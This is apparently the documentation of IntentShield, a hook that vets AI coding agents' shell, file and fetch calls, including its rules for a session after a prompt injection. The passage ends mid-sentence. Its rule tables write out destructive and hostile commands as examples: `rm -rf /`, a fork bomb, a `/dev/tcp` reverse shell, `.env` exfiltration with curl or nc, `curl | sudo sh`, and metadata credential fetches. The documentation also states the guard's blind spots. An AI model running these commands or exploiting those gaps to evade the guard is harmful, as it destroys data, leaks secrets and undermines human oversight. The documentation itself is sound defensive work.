# Built-in tool rules: what the hook denies and asks

> Describes main; the PyPI release 0.4.7 differs: see [CHANGELOG.md#unreleased](../CHANGELOG.md#unreleased).

By default the hooks check MCP calls only. `intentshield install <harness> --builtin-tools` also sends the harness's own shell,
file and web tools to the hook (the per-harness table is in [layers.md](layers.md#what-each-harness-lets-the-guard-do)). Run the
command again to change it, and install without the flag to go back.

With the flag the hook runs the dangerous-command rules (`src/intentshield/dangerous/`) on every shell command, file read and file
write, and the session rules (below) on every shell command, fetch and file access. The stricter verdict wins: a deny beats an ask
beats an allow. A key or cloud credential sent out is a deny even where the session rules would only have asked.

The rules read the call's text alone, parsed safely (`shlex` stages, the wrappers listed below, `bash -c`, `$(...)`,
here-documents, never executed), with linear-time patterns. They are **text rules and opt-in**, not a sandbox. What changed in each release
is in the [changelog](../CHANGELOG.md). Terms such as taint and verdict are in the [glossary](layers.md#terms).

- A **deny** cannot be approved in the prompt, so it is used where the target is plainly the whole machine or a secret.
- An **ask** is a prompt in an interactive Claude Code session, and a refusal where nobody can answer.
- `--review never` drops the asks of these rules and keeps the denies. It also refuses a call that went past a limit of the reader
  (see [limits on what is read](#limits-on-what-is-read)): there is no prompt to ask, and the part past the limit was not read.
  A grave ask of the [infrastructure and database rules](#the-infrastructure-and-database-rules) (a grave ask: see the first
  table there) is refused the same way.

On this page: [session rules](#session-rules) · [rules by command class](#rules-by-command-class) ·
[what the parser reads](#what-the-parser-reads) · [limits on what is read](#limits-on-what-is-read) ·
[when the user named it](#when-the-user-named-it) · [the guard's own files](#the-guards-own-files) ·
[the infrastructure and database rules](#the-infrastructure-and-database-rules) · [the allow list](#the-allow-list) ·
[which tools are covered](#which-tools-are-covered) · [what is not read](#what-is-not-read) ·
[known limits](#known-limits) · [what the study measured](#what-the-study-measured-about-these-rules)

## Session rules

The session rules apply to a shell command, fetch or file access:

- A command or fetch that reaches an address from an injected output is a deny.
- A command or fetch asks when it carries a value seen earlier in the session in a file that holds secrets (`.env`, `.netrc`,
  `.pgpass`, a credentials file, any file with a private key in it) to a host you did not name. They are remembered as
  salted hashes (`hooks.db` also keeps addresses seen in results: [SECURITY.md](../SECURITY.md)). A value counts when its name says so (`DB_PASSWORD`, not `TOKEN_EXPIRY` or `PUBLIC_KEY`) or when it looks random; a
  value under 8 characters or one ordinary word is not remembered. Lines printed by `grep -n`, `grep -H`, `rg` or a diff count too.
  The first 200,000 characters of a call are compared, and a longer call to such a host asks. `--review never` drops this ask.
- A command asks when it sends data (upload flags, POST, stdin into a network tool, `scp` or `rsync` push, `git push`) to an address
  that came only from a tool output, or pipes a script fetched from one into a shell.
- A command asks when it reads secrets (`.env`, `~/.ssh`, `.aws/credentials`, `printenv` piped on) and sends data out, unless the user
  named the destination. A secret held in an environment variable and written into a request is not read (see
  [what is not read](#what-is-not-read)).
- A command that holds a credential you did not give asks when it names an address. One form does not, while no result of the session
  was flagged: a database client that is given a password for `localhost`, `127.0.0.1` or `[::1]` and nothing that could send it on
  (`psql postgres://dev:PASSWORD@localhost/app -c 'select 1' | head`). The clients are `psql`, `pgcli`, `pg_isready`, `pg_dump`,
  `mongosh` and `redis-cli`, with the few options listed in `shell/plain.py`. A host option, a script file, a variable, a redirect
  to a file or another program on the line still asks. (`DATABASE_URL=postgres://... npm test` names no address to the reader and
  never asked.)
- Pages, search results and the output of `curl`, `gh` or other remote commands flag the session; the user's own files and local
  command output only warn (the rules fire on ordinary auth code and LLM prompts).
- One difference between the tools: in a session where an output tried to instruct the agent, `curl` to a host the user did not
  name asks, but `WebFetch` to one is not asked about (fetching a page an output linked to is how agents browse).
  - `WebFetch` is refused when the address came from the injected output: the address itself and anything under its path.
  - It asks when the address is another page of the host of such an address, or of a subdomain or the parent domain of that host,
    unless that host is a popular one or one the user named.
  - An address that carries a user name and password (`https://user:pw@host/`) the user did not give is refused in such a session
    and asked about in any other. A token in the query string is not read.
  - `--review never` turns the host rule and the user-name-and-password rule off.
- After an injection a read-only command, and an ordinary local build, test or version-control command such as `pytest` or
  `git commit`, still run; `rm`, `sed -i`, `pip install` and a download from a host the user did not name ask.
  - Under `--review always`, or when the command names a path that sets up code a later session runs, an ordinary command asks too.
  - A plain `curl` or `wget -qO-` download counts as read-only only when every host it reaches was named by the user.
  - Any read of a credential store, and a write to a shell startup file, SSH, a git hook or a harness's settings, asks.
- After an injection a `curl` to `localhost`, `127.0.0.1` or `[::1]` still runs, with or without `http://` and a port; `-X DELETE`
  asks.
- After an injection the file tools stay light. `Write` and `Edit` of an ordinary project file are allowed, where `echo hi > a.txt`,
  `sed -i` and `python build.py` ask. A file write asks for a credential store, a path that sets up code a later session runs, new
  content that carries a value from the injected output or names a host it named, a shell script that sends data out, and under
  `--review always`. The command that then runs the file is the one that asks.

## Rules by command class

Each row is a command class, the verdict, and the reason the hook gives or the case it stands for. A path is normalised before any
row reads it (see [what the parser reads](#what-the-parser-reads)).

### Destruction

| Command class | Verdict | Reason |
|---|---|---|
| Recursive `rm` of root, the home directory or a system directory: `/`, `~`, `/etc`, `/usr`, `/var/lib`, `/run`, `/nix`, `/cores`, `/lost+found`, `/mnt`, `/media`, `/Volumes`, `/srv`, `/opt` | deny | The target is the whole machine or everything the user has. |
| `rm ~/*`, `rm /*`, `rm ~/.*` (no `-r` or `-f` needed) | deny | Every file of the home directory or of the root. |
| `rm ~/Documents/*`, `rm /var/log/*`, `rm /etc/*` | ask | Every file of a protected directory. |
| Recursive `rm` of a folder of the home directory, whole or as `~/Downloads/*`: `~/Documents`, `~/Desktop`, `~/Downloads`, `~/Pictures`, `~/Music`, `~/Movies`, `~/Library`, `~/Developer`, `~/.config`, `~/.local` | deny | The folder holds the user's own files. A file below one (`rm -rf ~/Downloads/*.dmg`) is allowed. No prompt can approve a deny, so empty one of those folders by hand. |
| The folder and system names above, in any case: `~/documents`, `/ETC`, `/USERS/x` | deny | The same folders on a default macOS volume. Only the whole path counts, so `~/Documents/old` and `/tmp/ETC` are not caught. On a case-sensitive file system `~/documents` is another folder and still a deny. |
| `find ~ -delete` and `find / -delete` with no test on the name | deny | `-type`, `-mtime`, `-size` and `-empty` do not count as a test on the name: `find ~ -mtime +365 -delete` is a deny too. |
| `find ... -delete` at the home, a root, a system directory or a folder of the home, with `-o`, `!` or `-not` in it: `find ~ -name '*.tmp' -o -name '*.bak' -delete`, `find ~ ! -name keep -delete` | deny | The delete can remove files that none of its tests name; so can one written before the test, `find ~ -delete -name x`. Below a project (`find ~/proj ...`) it is allowed. |
| The same with `-prune` as well (`find ~ -name x -prune -o -print -delete`) | ask | Confirm what is pruned. |
| Names in parentheses, `find ~ \( -name '*.pyc' -o -name '*.pyo' \) -delete` | ask | Every file is named, but it runs over the whole home directory. |
| `find` that names the files it removes, at a system directory or at a folder of the home: `find /usr -name x -delete`, `find /us* -name x -delete`, `find /usr -name x -prune -delete`, `find ~/Documents -name '*.tmp' -delete` | ask | A delete by name is limited, but a system directory or a folder of the user's own files is not an ordinary project. |
| `find` of a folder of the home directory limited by age, size, emptiness or owner, not by name: `find ~/Downloads -mtime +30 -delete`, `-size +1G`, `-empty`, `-newer FILE` | ask | The reason names the test. |
| `find ~/Downloads -mtime -3 -delete` | deny | `-mtime -3` means the newest files, so it is no test that limits what is deleted. The reason says the find "has no test on the name, age or size" and deletes everything under the folder. |
| `find` that deletes everything in or above the working directory: `find . -delete`, `find . -type f -exec rm {} +`, `find . ! -name keep -delete`, `find . -print0 \| xargs -0 rm` | ask | It is `rm -rf .` in other words. A test before the delete on the name, age (`-mtime +30`), size or emptiness, a rare kind (`-type l`) or a test run by `-exec grep ... \;` makes it allowed, and so does a start inside the directory (`find build -delete`). |
| `find ~ -name .DS_Store -delete`, `find ~ -name '*.pyc' -delete`, `find ~ -name '*.tmp' -prune -delete` | allow | A find that deletes only the files it names is read like `rm` of those files and allowed at the home directory itself. It asks at a system directory and at a folder of the home. |
| `rsync --delete` (or `--remove-source-files`) onto root, the home directory or a system directory; `tar --remove-files` of one; `chattr -R` of one (`chattr -R +i ~`, `chattr -R +i /`) | deny | Other programs that empty the same targets as `rm`. |
| A glob that matches nearly every hidden entry of the home directory (`~/.[a-z]*`, `~/.??*`) | deny | Read like `~/.*`. |
| A glob with a partial name that can match a root, home or system directory, in `rm -r`, `mv`, `find -delete`, `rsync --delete` or `tar --remove-files`: `rm -rf /us*`, `rm -rf /[u]sr`, `rm -rf ~/Doc*`, `rm -rf ~/.s*`, `mv /et* /tmp` | deny | It is read like the protected path it can name. |
| The same glob inside a project or a directory that is not protected: `rm -rf build*`, `rm *.pyc`, `rm -rf node_modules/.cache/*`, `rm -rf ~/proj*`, `rm -rf /tmp/x*`, `rm -rf /usr/lib/python3*` | allow | No protected path matches it. |
| `rm -rf ./.*` | ask | The same as `rm -rf .*`: everything in or above the working directory. |
| `sudo rm -rf` of a direct subdirectory of a system directory (`/opt/app`, `/etc/app.d`) | ask | A clean-up that is common; a deny cannot be approved. |
| `rm -rf` of a variable that may be empty after a root or home, or before a slash: `/$DIR`, `~/$DIR`, `$HOME/$DIR`, `/*$DIR`, `$DIR/`, `$DIR/*` | ask | If the variable is empty the command deletes a root or home. |
| `rm -rf "$DIR"`, `rm -rf $dir`: the variable alone | ask | An empty variable deletes nothing here, but the path is only known when the command runs; the reason says so. A path that the line spells (`OUT=build; DEST=$OUT/web`) is judged as written out. |
| A write to a block device, `mkfs`, `wipefs`, by a redirect, `dd`, `cp`, `tee`, an editor, or the Write, Edit, MultiEdit and NotebookEdit tools (also `/dev//sda`, `/dev/./sda`) | deny | The disk is destroyed. `rm` and `mv` of the device node are not a write of the disk and are allowed. |
| `dd if=/dev/sda of=FILE`, `cat /dev/disk0` | ask | It reads the whole disk, with every secret on it. |
| A fork bomb | deny | The machine stops. |
| `rm -rf .git`, `rm -r .git/objects`, `find .git -delete` | ask | Commits, branches and stashes that are nowhere else are lost. Files inside (`rm -f .git/index.lock`), a `find` with a name test, and a repository under `/tmp`, `node_modules` or `vendor` are allowed. |

### Mode and owner

| Command class | Verdict | Reason |
|---|---|---|
| Recursive `chmod` or `chown` of root or a system directory, whatever the mode: `chmod -R 644 /`, `chown -R me /usr/lib`, `chown -R me /usr/local` | deny | The target is the whole machine. |
| Recursive `chmod` or `chown` of the home directory with `sudo` (`sudo chown -R me ~`, `sudo chmod -R 755 ~`), or with a zero or world-writable mode, or together with another protected directory | deny | The target is everything the user has. |
| Recursive `chmod` or `chown` of the home directory without `sudo` (`chown -R me ~`, `chmod -R 755 ~`) | ask | Confirm it. |
| `chmod 777`; `chmod` to `000` or to a world-writable mode, or any `chown`, of a system path (not `chmod 644 /etc/hosts`) | ask | The path is a system file. |
| Recursive `chmod` of `/usr/local` | ask | Confirm it. A directory below it, such as `/usr/local/lib`, is not asked about. |
| Recursive `chown` of `/usr/local` to the current user: `chown -R $USER` or `chown -R $(whoami)` | ask | Homebrew's own advice. To another user it is a deny. |
| `chown`, `chgrp`, `chattr` or `setfacl` of a credential file: `chown other ~/.ssh/id_rsa`; `chmod 644 ~/.ssh/id_rsa` | ask | Another account may then read the secret. Taking the file for yourself (`chown $USER`) and closing it (`chmod 600`) are allowed. |
| `setfacl` of a system path: `setfacl -m u:web:rw /var/run/docker.sock` | ask | It opens a system file to an account. |

### The machine as a whole

| Command class | Verdict | Reason |
|---|---|---|
| Power: `reboot`, `shutdown now`, `poweroff`, `halt`, `init 0`, `systemctl reboot`, `systemctl isolate rescue.target`, `systemctl suspend` | ask | It stops the machine, or the one at the other end of `ssh`. `shutdown -c` cancels one and is allowed. |
| Every process of a user: `kill -9 -1`, `killall -9 -u $USER`, `pkill -u me`, `pkill -9 .` | ask | It ends the session and all unsaved work. A process number or a name (`kill -9 4242`, `pkill node`) is allowed. |
| Protection turned off: `iptables -F`, `nft flush ruleset`, `ufw disable`, `pfctl -d`, `setenforce 0`, `spctl --master-disable`, `csrutil disable`, `systemctl stop firewalld` | ask | The firewall or the access control is gone for every program. Reading the state (`iptables -L`) is allowed. |
| Another source for packages: `npm config set registry URL` (also `pnpm`, `yarn`), `pip config set global.index-url URL`, `gem sources --add URL`, `bundle config set mirror...`, `go env -w GOPROXY=URL` | ask | Every later install comes from there. The official registries and `localhost` are allowed. |
| Checks on packages turned off: `npm config set strict-ssl false`, `go env -w GOSUMDB=off` | ask | Later installs are not checked. |
| The credentials of a cloud machine: `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/`, the token address of `metadata.google.internal` | ask | What comes back is a key of the machine's account. Other metadata (`.../latest/meta-data/instance-id`) is allowed. |

### Git

| Command class | Verdict | Reason |
|---|---|---|
| Force-push or deletion of a shared branch: `main`, `master`, `develop`, `release`, `release/...`, `release-1.2`, `hotfix`, ...; also by refspec (`HEAD:main`) | deny | It rewrites or removes history others rely on. |
| Any other force-push, including the usual one after a rebase (`git push --force-with-lease origin HEAD`, `git push -f origin my-feature`) and a branch such as `release-candidate` | ask | `HEAD` may be a feature branch. |
| Hook bypass: `--no-verify`, `git commit -n`, setting `core.hooksPath` | ask | The hooks are a check the user set up. Reading or unsetting `core.hooksPath` does not ask. |
| `git config core.fsmonitor PROGRAM` (a value that is not `true` or `false`) | ask | Git runs the program on every `git status`. `git config core.fsmonitor true` and a read do not ask. The command that another setting names (`core.sshCommand`, `core.pager`, `credential.helper '!...'`, `alias.x '!...'`) gets its own verdict; an alias that is only saved is held for a deny alone. |
| `git grep -Osh WORD` | ask | It runs every file it finds with a shell or an interpreter. |
| The same bypass through the environment: `GIT_CONFIG_KEY_0=core.hooksPath`, `GIT_CONFIG_PARAMETERS`, `export HUSKY=0; git commit` | ask | Same reason. |
| `git reset --hard`, `git restore .`, `git clean -f`, `git stash drop`, `git stash clear`, `git worktree remove --force` | ask | They discard work. `git clean -n` deletes nothing and does not ask. |
| `git checkout -f`, `git checkout --force`, `git switch -f`, `git switch --discard-changes` | ask | They throw away uncommitted changes. |

### Credentials: reading

| Command class | Verdict | Reason |
|---|---|---|
| A read of an SSH private key, a cloud credential file, `/etc/shadow`, `~/.netrc` or a keychain | deny | A secret. |
| A file in `~/.ssh` named like a key: `id_*`, `identity`, `*_rsa`, `*_ed25519`, `.pem`, `.key`, `.ppk`, or a copy such as `id_rsa.bak` | deny | The reason says "an SSH private key". A file that is there to read and starts with a private-key header is one too. |
| A file in `~/.ssh` that is a known public or config file: `config`, `config.d/*`, `known_hosts`, `authorized_keys`, `allowed_signers`, `environment`, `rc`, `*.pub`, and their backups (`config.bak`, `config~`, `known_hosts.old`) | allow | These hold no secret. |
| Any other file in `~/.ssh` | ask | The reason says it is not a known public file and may be a private key. |
| `cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys` | deny | A stranger's key looks the same. It becomes an ask only when the prompt names the path in full (`~/.ssh/authorized_keys`). |
| The directory of a credential store, or a glob over it: `cat ~/.ssh`, `cat ~/.ssh/*`, `cat ~/.aws`, `cat ~/.aws/*`, `cat ~/.aws/c*`, `~/.gnupg` | deny | It reads the keys inside. |
| A key or cloud credential named with a glob in the directory as well as the file: `cat ~/.s*h/id_*`, `cat ~/.a?s/*`, `cat ~/.[a]ws/cred*` | deny | A directory glob that can match `.ssh`, `.aws` or another credential directory is read as that directory. `cat ~/.*/config` asks. |
| `~/.netrc` or `~/.vault-token` named with a glob in the name: `cat ~/.net?c`, `cat ~/.[n]etrc`, `cat ~/.vault-t*` | deny | A glob that can name a credential file is read as that file. |
| Another file asked about by its name, named with a glob: `cat ~/.npm?c`, `cat ~/.git-credentia?s`, `cat ~/.oci/conf?g` | ask | A glob that can name a credential file is read as that file. |
| A glob that also matches many ordinary hidden files: `cat ~/.n*`, `cat ~/.*rc`, `cat ~/.v*` | ask | It can reach `~/.netrc` or `~/.vault-token` but reads many other files too. A glob of this kind that can reach only files asked about by name (`cat ~/.p*`, `cat ~/.git*`) is allowed, and `cat ~/.*` and `ls ~/.*` are not changed. |
| A glob in the directory part that can only be the keyring or keychain directory: `cat ~/.local/share/*/x.json`, `cat ~/Library/*/x.plist` | ask | It is a read of some application's data. A last part that can name a keyring file (`~/.local/share/*/login.keyring`, `~/Library/*/*.keychain-db`, `~/.local/share/*/*`) is a deny. |
| A key read into a command by `$(< ~/.ssh/id_rsa)`, or by a loop fed from one | deny | The key reaches the command line. |
| A read of `.env` (also `.env.production.local` and other names with two suffixes), a `.pem` that is not a certificate, or a cloud token. `aws configure get` asks for a key, not for `region` | ask | Likely a secret. A name whose last suffix is `.example`, `.sample`, `.template` or `.dist` is a template and is allowed. A glob that can name an `.env` file (`.env*`, `.e*`, `*.env`) asks like the file; `*` and `.*` do not. |
| A read of a harness's own credential file: `~/.codex/auth.json`, `~/.gemini/oauth_creds.json`, `~/.gemini/mcp-oauth-tokens.json`, `~/.claude.json`, `~/.copilot/config.json`, `providers.json` and `mcp-oauth-config/` beside it, `~/.mcp-auth/`, `~/.claude/.credentials.json` | ask | They hold the harness's tokens or your model keys. The last is covered on a report that some Claude Code installs keep it there, which the vendor pages archived here do not confirm. |
| `~/.kube`, `~/.docker`, `~/.config/gh` and `~/.config/gcloud` as a directory or by a glob | ask | They hold cluster, registry and token files. |
| `~/.config/git/credentials` (git's credential file in the XDG directory), read like `~/.git-credentials` | ask | It holds tokens in plain text. |
| The token file of another tool: `~/.cache/huggingface/token`, `~/.openai/auth.json`, `~/.anthropic/api_key`, `~/.databrickscfg`, `~/.fly/config.yml`, `~/.composer/auth.json`, `~/.gradle/gradle.properties`, GitHub Copilot's `hosts.json` | ask | They hold tokens in plain text. Also those of Stripe, Vercel, Railway, Netlify, Wrangler and cloudflared. |
| A search of the home, of a directory above it (`/`, `/Users`, `/home`, `~/..`), or of `~/.config`, `~/.local`, `~/.local/share`, `~/Library` or `~/Library/Application Support`: the Grep tool, or `grep -r`, `grep -R`, `egrep`, `fgrep`, `rg`, `ag`, `ack` | ask | It reaches `~/.ssh` and `~/.aws`. With no path the search starts at the working directory. A search inside a project is allowed, and so is one that lists names or counts (`-l`, `-L`, `-c`, `-q`). Skipping names does not lift the ask (see [what the parser reads](#what-the-parser-reads)). |
| `find` at the home, above it or at those directories, running a reader (`-exec`, `-execdir`, `-ok`, or `\| xargs`) on a name test that can match a key: `-name 'id_*'`, `'*_rsa'`, `-regex '.*id_rsa'`, `-name credentials` | deny | The pattern is tried against the names of keys and credential files and gets the verdict of the name it can only be, as `cat ~/.ssh/id_*` does. |
| The same `find` where the pattern can only match a file that holds secrets (`.env*`, `*.pem`, `*.p12`) | ask | Likely secrets. |
| The same `find` with no test on the name, or `-name '*'` (`find ~ -type f -exec cat {} +`) | ask | It reads every file under the home directory. A start inside a project is allowed. |
| A glob that can only be a system secret: `cat /etc/shado?`, `/etc/ssh/ssh_host_*_key`, `/proc/*/environ` | deny | The glob can only name a system secret. |
| A glob that also reaches many ordinary files of `/etc`: `cat /etc/*`, `cat /etc/s*` | ask | The glob also reaches many ordinary files of `/etc`. |
| A key or a cloud credential file read by `. FILE` (as `source FILE`), by `tr`, `fmt`, `column`, `expand`, `unexpand`, `comm`, `join`, `pr`, `iconv`, `shuf`, `col` or `rs`, or by `python3 -m json.tool\|base64\|gzip\|tokenize\|pprint FILE` | deny | They read the file, so it gets the verdict of `cat FILE`. |
| Reading `/etc/sudoers` | ask | It holds rules, not secrets. Writing it is a deny (see the write forms below). |
| A key or cloud credential named as an argument by a program that no rule reads: `git add ~/.ssh/id_rsa`, `ln -s ~/.ssh/id_rsa x`, `gh gist create`, `az`, `rsync` to a local directory, `curl file://...`; or fed to one on its input: `gh secret set X < ~/.ssh/id_rsa` | ask | The program may send it out. A listing, a mode, a count or a login does not trigger it (`ls`, `stat`, `chmod`, `ssh -i`, `ssh-add`, `ssh-keygen`). It covers the secrets that are denies when read; a `.env` file still needs a program that reads it, such as `cat`. |
| `ln -s` of the home, `/`, a system directory or `~/Documents` and the like | ask | The link makes a path that later calls read through as that directory. |
| The key named by `ssh -i`, `scp -i`, `-o IdentityFile=KEY` or `-o IdentityFile KEY`, and the list named by `-o UserKnownHostsFile` or `-o GlobalKnownHostsFile` | allow | It only signs a login and is not a read of the key, also inside `bash -c`, `bash -lc` and `sh -c` (how Codex CLI sends a command). A copy of a private key (`id_rsa.bak`, `id_ed25519~`) is the key. |
| A file named like a key inside a test directory of the project: `tests/fixtures/id_rsa` (a relative path) | ask | A test fixture, probably not a real key. |
| The same, by an absolute path | ask | Only when the file lies inside the call's working directory and in no directory that starts with a dot. `~/tests/id_rsa` and a test directory outside the working directory are denies. |

### Credentials: sending

| Command class | Verdict | Reason |
|---|---|---|
| A sensitive file sent to a network destination | deny | A key or cloud credential leaves the machine. |
| The output of `cat .env` put into a request to a host the user did not name: `curl -d "$(cat .env)" HOST` | deny | Secrets leave the machine. |
| `.env` piped to a program that sends it out: `cat .env \| curl -d @- HOST`, `cat .env \| nc HOST 80` | ask | The same data leaves the machine, but the pipe is judged by the read of `.env`, which asks. A key or a cloud credential piped the same way is a deny. The two spellings differ; see below the table. |
| An `.env` or similar file that holds secrets sent out as a file | ask | Likely secrets. |
| An upload of a file (`curl -d @data.json`, `aws s3 cp`) to a host the user did not name | ask | The data may leave the machine. |
| Another `gsutil` or `rclone` command that names a remote the user did not (`rclone touch r:x`) | ask | It may change or send something there. |
| `gsutil ls`, `cat`, `du` or `stat`, or `rclone ls`, `lsd`, `lsf` or `size`, whose output is only shown, or goes through filters such as `head`, `grep`, `sort` or `jq` | allow | It only reads. The whole line must be of that shape: a file it is saved to, a variable, a loop or group, a second line or any other program still asks. |
| A reverse shell: `bash -i >& /dev/tcp/...`, or a shell that reads from a socket opened with `exec 3<>/dev/tcp/HOST/PORT` | deny | A remote party gets a shell. The `exec` form is a deny when something reads the socket (a `while read` loop, a shell, `eval`, `<&3` or `$line`). |
| A raw socket to another machine (`exec 3<>/dev/tcp/10.0.0.1/80`) that nothing reads | ask | It may be a port probe. One to localhost is allowed. |

### Downloads

| Command class | Verdict | Reason |
|---|---|---|
| `curl ... \| sh` | ask | It runs code the user has not read. |
| `curl ... \| sudo sh`, or a script that comes over plain HTTP or from a bare IP address that is not on this machine | deny | The shell runs as root, or the script can be changed on the way. |
| `sudo curl ... \| sh`, and a script from `localhost` | ask | The download is not run as root, or it is local. |
| Interpreter code on the command line that downloads text and runs text: `python3 -c "exec(urlopen(URL).read())"`, `node -e "fetch(URL)...then(eval)"`, `php -r`, `ruby -e`, `perl -e` | ask | The same as `curl ... \| sh` in one program. The code is searched as text, not parsed: a script in a file, and a call made under another name, are not seen. |
| A download saved and then run on the same line: `curl -o i.sh URL && bash i.sh`, `curl URL > i.sh; sh i.sh`, `curl URL \| tee i.sh && sh i.sh` | ask | The same as `curl ... \| sh` in two steps. |
| The output of a download as the command itself: `$(curl URL)`; a download that `tee` hands to a shell: `curl URL \| tee >(sh)` | ask | It runs code the user has not read. `x=$(curl URL)` is a value and is allowed, unless a shell on the line is given it (`echo "$x" \| sh`). |
| Decoded text that a shell or interpreter runs, when the command holds it and it spells a command these tables deny: `echo ... \| base64 -d \| sh`, `eval "$(... \| xxd -r -p)"` | deny | It is read like the command it becomes, and gets that command's verdict. |
| The same where the text is not in the command: `base64 -d payload.b64 \| sh` | ask | What runs cannot be read. |

### Persistence and the guard

| Command class | Verdict | Reason |
|---|---|---|
| A write to a shell startup file, cron, a launchd or systemd unit, a git hook or a CI workflow | ask | It runs later without the user. `.zshrc` and `.zshrc.local` ask; a copy that nothing runs (`.zshrc.bak`, `.bashrc.orig`, `.bashrc~`) does not. |
| A write to `authorized_keys` or sudoers, or to any access file by any of the write forms listed under [what the parser reads](#what-the-parser-reads) | deny | It gives access to the machine. |
| Deleting or emptying a key or an access file, by `rm`, `truncate`, `shred`, the Write tool, a redirect (`> ~/.ssh/id_rsa`, `echo x >> ~/.aws/credentials`) or a copy over it | ask | The key is lost or replaced. |
| Making an account or giving it administrator rights: `useradd`, `adduser`, `newusers`, `chpasswd`, `visudo`, `usermod -aG sudo\|admin\|wheel\|root`, `gpasswd -a USER sudo`, `passwd USER`, `sudo passwd`, `dscl . -create\|-passwd\|-append\|-delete`, `sysadminctl -addUser\|-resetPasswordFor` | ask | It changes who can log in. `usermod -aG docker $USER`, a bare `passwd`, `dscl . -read` and `id` do not ask. |
| Anything that changes the guard itself | ask | See [the guard's own files](#the-guards-own-files). |

### Too big to read

| Command class | Verdict | Reason |
|---|---|---|
| A path, a command, a brace list or a loop past a limit | ask | The limit is named in the reason. With `--review never` it is a deny. See [limits on what is read](#limits-on-what-is-read). |

## What the parser reads

### Commands, variables and groups

- A command inside a one-line control structure (`if ...; then X; fi`, `for ...; do X; done`, `while`, `{ X; }`, `! X`, `time`, a
  one-line function body) is read like the same command alone.
- Inside one command line it follows `cd`, `pushd` and `popd` (`cd ~ && rm -rf Documents` deletes the home directory's
  `Documents`), variables set earlier in that line (`RM=rm; $RM -rf /`, `for d in / b; do rm -rf "$d"; done`), `$'...'` quoting and
  brace lists (`rm -rf {/,}`, `{rm,-rf,/}`). The directory a `cd` went to is not known across two calls. `$'...'` is decoded
  where the shell reads it as one word, also in the text given to `bash -c`, `bash -lc`, `sh -c` or `eval`, so `rm -rf $'\x2f'`
  gets one verdict in every shape. `$"..."` is read as `"..."` (`rm -rf $"/"` is `rm -rf /`). `sh` is read as bash reads it.
- The value of a variable that stands outside double quotes is also read cut into words, as `bash` cuts it: `x='rm -rf'; $x ~` is
  `rm -rf ~`, and `rm -rf "$x"` names one file. The stricter of the two verdicts counts.
- A variable made of others on the line is followed too (`y=$x`, `t="${b}etc"`, `for d in $dirs`, `o+=f`).
- **Functions, arguments and arrays** are filled in where they are used, and the line is then read once more:
  - the arguments of a function that the line defines: `clean() { rm -rf "$1"; }; clean ~` is `rm -rf ~`, also with `$@`, `${1:-x}`,
    `"${@:2}"`, `shift`, a loop over the arguments and a function that calls another one;
  - those of `set -- ...` and of a shell's code (`bash -c 'rm -rf "$1"' _ ~`, also after `find -exec`);
  - the words of an array: `a=(--force); git push "${a[@]}"`, `a+=(...)`, `a[1]=x`, `${a[1]}`, `${a[@]:1}`;
  - `${x%/}`, `${x,,}` and `${x^^}`, and `${x:-other}` when the line has given `x` a value: each counts as `$x`. One difference:
    `rm -rf "$d"` is an ask when the line does not show the value of `d` (`d=$(mktemp -d)`), and `rm -rf "${d%/}"` is allowed.

  The stricter of the two verdicts counts. IntentShield asks when the line written out this way has more than 300,000 characters,
  or eight times the commands, words or substitutions that it reads of a line. It also asks about more than 25 brackets inside each
  other, and about variables made of others with more than 10,000 characters of values.
- A variable set to a value that holds `$HOME` is followed as `~` is (`f=$HOME/.ssh/id_rsa; cat $f`); one set from a command
  (`x=$(echo ~/.ssh/id_rsa); cat $x`) or from the environment is not.
- A parenthesis that is a word of its own (`\(`, `'('`) is read as the shell's own, because many programs hand their words to a
  shell; `echo \( rm -rf / \)` is therefore a deny. A command with a `find` in it is also read with the parenthesis as an argument,
  so `find / \( -type f \) -delete` is one command, and the stricter of the two verdicts counts.
- A `;` that is a word of its own (`\;`, `';'`) is an argument, not the end of the command, so `find / -exec echo {} \; -delete`
  is read to the end and `echo a \; rm -rf /` is an `echo` with five arguments. It still ends a command where the program joins its words
  with spaces and hands them to a shell: `watch`, `watchexec`, `parallel`, `firejail`, `ssh host ...`, `eval`, and the
  remote-shell clients `autossh`, `rsh`, `rexec`, `plink`, `mosh`, `tsh ssh` and `gcloud compute ssh`
  (`watch echo a \; rm -rf /` is a deny). The other words of those clients are not read: `rsh host rm -rf /` is allowed. `sudo -s` and `sudo -i` escape it, so it stays a word there.
- The words a plain `read NAME` is given by `echo`, `printf` or a here-string are the values of its variable
  (`echo ~/.ssh/id_rsa | while read f; do cat "$f"; done` is `cat ~/.ssh/id_rsa`).

### Here-documents and quotes

- The body of a here-document is the text of a file or of a program's input, not commands, also inside `bash -c`, `bash -lc` or
  `sh -c` (how Codex CLI sends every command): `bash -lc "cat > NOTES.md <<'EOF' ... EOF"` gets the verdict of the same command
  alone. A body that a shell runs (`bash <<'EOF'`) is read as commands. A `<<` inside quotes or after `#` does not start a
  here-document, so it does not hide the lines after it: `echo "<<EOF"` followed by a line `rm -rf /` is a deny.
  - A here-string (`<<<`) takes no body, and `<<` inside `$(( ))`, `(( ))`, `$[ ]` or `[[ ]]` is not a here-document.
  - The delimiter is read as the shell reads it: quoted in part or whole, any characters, any length. `<<-` strips leading tabs.
    The terminator is the delimiter alone on its line, and the body starts after the first newline outside quotes. When no
    terminator line is found, the lines after the operator are read as commands. In a body whose delimiter is quoted no line
    is joined, as in bash: a body line that ends in a backslash does not swallow the terminator. In an unquoted body the lines
    are joined first, so there `E\` on one line and `OF` on the next end an `EOF` body.
  - A here-document written to a file (`cat > deploy.sh <<'EOF'`) is a file being written, whatever the file's name. Only a shell
    as the program (`bash <<'EOF'`, `cat <<EOF | sh`, `sudo bash <<'EOF'`) makes the body commands.
- Single-quoted text is data, also in the text given to `bash -c`, `bash -lc`, `sh -c` or `eval`: a commit message in single
  quotes that names `$(cat ~/.ssh/id_rsa)`, sent through `bash -lc` as Codex CLI sends it, gets the verdict of the same command
  alone. A `$(` or a backtick escaped with a backslash inside double quotes is text to the shell that reads the quotes
  (`echo "\$(x)"`), and a substitution to a shell that is given the string: `bash -c "echo \"\$(rm -rf /)\""` is a deny. A pair of
  backticks is read as one word, like `$(...)`.
- A quoted string with more than one line that a shell is given (`bash -lc '# note` and the command on the next line) is read
  line by line, as that shell reads it: a comment line at its top ends at its newline and does not change the verdict of the
  lines after it.
- A `$(...)`, a backtick pair or a `${...}` expansion inside double quotes has quotes of its own: `echo "$(echo "'")"` and
  `echo "${x:-"'"}"` are each one string, and what
  follows it on the line or on the next is a command. Eight levels are followed. This reader does not know every construct
